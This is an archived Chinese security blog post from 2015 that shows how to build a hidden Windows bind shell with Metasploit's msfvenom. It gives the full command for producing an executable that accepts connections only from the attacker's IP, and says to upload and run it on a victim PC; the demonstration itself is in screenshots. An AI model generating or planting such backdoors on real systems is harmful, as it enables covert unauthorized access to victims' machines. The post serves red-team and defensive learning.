---
title: 别动我的shell
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Don-t_touch_my_shell.html
published_at: '2015-09-23'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- metasploit
summary: 别动我的shellMSF 通过ACL隐藏Bind Shell1root@kali:~# msfvenom -p windows/shell_hidden_bind_tcp LPORT=8889 AHOST=192.168.52.129
  -f exe > hidden_shell.exe AHOST 就是攻击者的IP：
license: 版权归原作者所有
content_hash: sha256:5d394a8663dedb7a3bc83f502b6915755fb0db63d83cd7f3a20ccfbf171391a4
---

> **原文标题**：别动我的shell
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Don-t_touch_my_shell.html>
> **发布日期**：2015-09-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

MSF 通过ACL隐藏Bind Shell

```routeros
root@kali:~# msfvenom -p windows/shell_hidden_bind_tcp LPORT=8889 AHOST=192.168.52.129 -f exe > hidden_shell.exe
```

> `AHOST` **就是攻击者的IP：**

![1442976249708.png](./images/01.webp)

将exe上传至受害者PC并运行：

![1442976386660.png](./images/02.webp)

这里端口已经开了。

在同段下其他机器连接该端口：

![1442977020602.png](./images/03.webp)

攻击者连接：

![1442977113824.png](./images/04.webp)
